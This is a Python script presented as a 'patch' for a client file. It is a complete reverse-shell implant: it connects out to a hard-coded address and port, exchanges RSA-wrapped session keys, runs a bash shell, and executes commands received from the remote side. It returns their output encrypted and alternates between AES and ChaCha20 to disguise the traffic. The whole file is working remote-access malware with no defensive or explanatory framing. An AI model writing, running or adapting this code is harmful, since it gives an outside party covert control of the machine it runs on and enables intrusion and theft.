# Patch for persistent shell session in client.py

import socket
import base64
import subprocess
import os
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP, AES, ChaCha20
from Crypto.Random import get_random_bytes

SERVER_IP = '192.168.1.166'
SERVER_PORT = 4444

def encrypt_aes(key, iv, plaintext):
    cipher = AES.new(key, AES.MODE_CBC, iv)
    pt_bytes = plaintext.encode('utf-8')
    pad_len = 16 - len(pt_bytes) % 16
    pt_padded = pt_bytes + bytes([pad_len] * pad_len)
    return base64.b64encode(cipher.encrypt(pt_padded)).decode('utf-8')

def decrypt_aes(key, iv, ciphertext_b64):
    ct = base64.b64decode(ciphertext_b64)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    pt_padded = cipher.decrypt(ct)
    pad_len = pt_padded[-1]
    return pt_padded[:-pad_len].decode('utf-8')

def encrypt_chacha(key, nonce, plaintext):
    cipher = ChaCha20.new(key=key, nonce=nonce)
    ct = cipher.encrypt(plaintext.encode('utf-8'))
    return base64.b64encode(ct).decode('utf-8')

def decrypt_chacha(key, nonce, ciphertext_b64):
    ct = base64.b64decode(ciphertext_b64)
    cipher = ChaCha20.new(key=key, nonce=nonce)
    pt = cipher.decrypt(ct)
    return pt.decode('utf-8')

def rsa_encrypt(public_key_pem, message_bytes):
    public_key = RSA.import_key(public_key_pem)
    cipher_rsa = PKCS1_OAEP.new(public_key)
    return cipher_rsa.encrypt(message_bytes)

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.connect((SERVER_IP, SERVER_PORT))

    public_key_pem = b''
    while not public_key_pem.endswith(b'-----END PUBLIC KEY-----\n'):
        public_key_pem += s.recv(1024)

    aes_key = get_random_bytes(16)
    aes_iv = get_random_bytes(16)
    chacha_key = get_random_bytes(32)
    chacha_nonce = get_random_bytes(8)

    combined = aes_key + aes_iv
    encrypted = rsa_encrypt(public_key_pem, combined)
    s.sendall(base64.b64encode(encrypted) + b'\n')

    encrypt_func = lambda text: encrypt_aes(aes_key, aes_iv, text)
    decrypt_func = lambda text: decrypt_aes(aes_key, aes_iv, text)
    current_algo = 'aes'

    shell = subprocess.Popen(["/bin/bash"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    command_count = 0

    while True:
        encrypted_cmd_b64 = b''
        while not encrypted_cmd_b64.endswith(b'\n'):
            encrypted_cmd_b64 += s.recv(4096)
        encrypted_cmd_b64 = encrypted_cmd_b64.strip().decode()

        cmd = decrypt_func(encrypted_cmd_b64)
        command_count += 1

        if cmd.lower() in ['exit', 'quit']:
            break

        if command_count % 10 == 0:
            if current_algo == 'aes':
                encrypt_func = lambda text: encrypt_chacha(chacha_key, chacha_nonce, text)
                decrypt_func = lambda text: decrypt_chacha(chacha_key, chacha_nonce, text)
                current_algo = 'chacha'
                chacha_combined = chacha_key + chacha_nonce
                encrypted_chacha = rsa_encrypt(public_key_pem, chacha_combined)
                s.sendall(base64.b64encode(encrypted_chacha) + b'\n')
            else:
                encrypt_func = lambda text: encrypt_aes(aes_key, aes_iv, text)
                decrypt_func = lambda text: decrypt_aes(aes_key, aes_iv, text)
                current_algo = 'aes'
            continue

        shell.stdin.write(cmd + "\necho __END_OF_CMD__\n")
        shell.stdin.flush()

        output_text = ""
        while True:
            line = shell.stdout.readline()
            if "__END_OF_CMD__" in line:
                break
            output_text += line


        encrypted_output = encrypt_func(output_text)
        s.sendall((encrypted_output + '\n').encode())

    shell.terminate()
    s.close()

if __name__ == "__main__":
    main()
